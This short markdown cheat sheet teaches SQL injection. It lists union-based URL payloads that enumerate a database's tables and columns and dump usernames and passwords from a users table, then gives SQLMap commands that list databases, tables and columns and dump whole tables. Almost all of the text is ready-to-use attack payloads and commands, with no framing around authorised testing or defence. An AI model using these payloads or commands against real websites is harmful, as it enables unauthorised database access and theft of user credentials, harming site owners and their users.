# Welcome to SQLi!

Here are the basics for SQL injection in a url:
```bash
?id=-1'union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--+ // This is to get the tables in the current database.

?id=-1'union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database()--+ // This is to get the columns of all tables in the current database.

?id=-1'union select 1,group_concat(username),group_concat(password) from users--+ // This one outputs all the users usernames and passwords from the users table.
```

## Using SQLMap

SQLMap makes the above easier, and can be downloaded via:
```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
```

Then run the following commands for various tasks:
```bash
To get database list with SQLMap, use the following:

python sqlmap.py -u [url here]?id= --dbs

To get all tables in DB:

python sqlmap.py -u [url here] --tables -D [database name here]

To get all columns from table:

python sqlmap.py -u [url here] --columns -D [db name]-T [table name]

Dump table:

python sqlmap.py -u [url here] --dump -D [db name] -T [table name]

```
